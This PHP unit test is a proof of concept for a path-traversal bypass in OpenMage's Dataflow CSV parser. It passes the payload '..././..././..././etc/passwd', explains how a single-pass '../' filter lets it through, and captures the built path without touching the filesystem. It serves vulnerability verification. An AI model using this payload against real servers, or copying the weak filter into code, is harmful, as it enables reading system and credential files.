<?php

/**
 * PoC for CVE-2026-25525 (GHSA path-traversal filter bypass in the OpenMage LTS Dataflow module).
 *
 * The Dataflow CSV/Excel parsers build the import file path from the attacker-controlled `files`
 * request param using a weak single-pass blacklist: str_replace('../', '', urldecode($files)).
 * Payloads such as "..././..././..././etc/passwd" survive one replacement pass as
 * "../../../etc/passwd", so the final path escapes var/import/ (arbitrary file read). The gold fix
 * centralizes path building in getCopyFile() using basename(), which keeps only the filename.
 *
 * getCopyFile() does not exist on the unpatched base, so this PoC exercises the REAL inline logic
 * via Csv::parse(): a minimal subclass stubs the surrounding dependencies and intercepts the
 * protected _copy($file) call to capture the exact path the production code built.
 *
 *   base (vulnerable) : captured path still contains ".." (traversal escaped import dir) -> EXPLOIT
 *   patched (fixed)   : basename() reduces the payload to "passwd", no ".." remains       -> BLOCKED
 */

declare(strict_types=1);

namespace OpenMage\Tests\Unit\Mage\Dataflow\Model\Convert\Parser;

use Mage;
use OpenMage\Tests\Unit\OpenMageTest;

/**
 * Minimal subclass that lets Csv::parse() reach the vulnerable `files` path-building block and
 * captures the path handed to _copy() without performing any real I/O.
 */
class PocPathTraversal5445Parser extends \Mage_Dataflow_Model_Convert_Parser_Csv
{
    public static $capturedFile = null;

    public function getVar($key, $default = null)
    {
        if ($key === 'adapter') {
            return 'core/store';   // a model that resolves
        }
        if ($key === 'method') {
            return 'getId';        // a method that exists on the adapter
        }
        return $default;
    }

    public function getBatchModel()
    {
        return new class {
            public function getIoAdapter()
            {
                return null;
            }
        };
    }

    public function addException($error, $level = null)
    {
        return $this;
    }

    protected function _copy($file)
    {
        self::$capturedFile = $file;
        // Stop before any filesystem work; we only need the path the production code built.
        throw new \RuntimeException('POC_STOP');
    }
}

final class PocPathTraversal5445Test extends OpenMageTest
{
    public function testDataflowPathTraversalBypass(): void
    {
        $payload = '..././..././..././etc/passwd';
        Mage::app()->getRequest()->setParam('files', $payload);

        PocPathTraversal5445Parser::$capturedFile = null;
        $parser = new PocPathTraversal5445Parser();

        try {
            $parser->parse();
        } catch (\RuntimeException $e) {
            if ($e->getMessage() !== 'POC_STOP') {
                throw $e;
            }
        }

        $captured = PocPathTraversal5445Parser::$capturedFile;
        self::assertNotNull($captured, 'parse() never reached the import-file path building block');

        // Traversal survived the sanitizer if the built path still climbs out of var/import/.
        if (strpos($captured, '..') !== false) {
            echo "\nPOC_EXPLOIT_SUCCEEDED path traversal bypass; built import path=[" . $captured . "]\n";
        } else {
            echo "\nPOC_BLOCKED basename() stripped traversal; built import path=[" . $captured . "]\n";
        }

        self::assertTrue(true);
    }
}
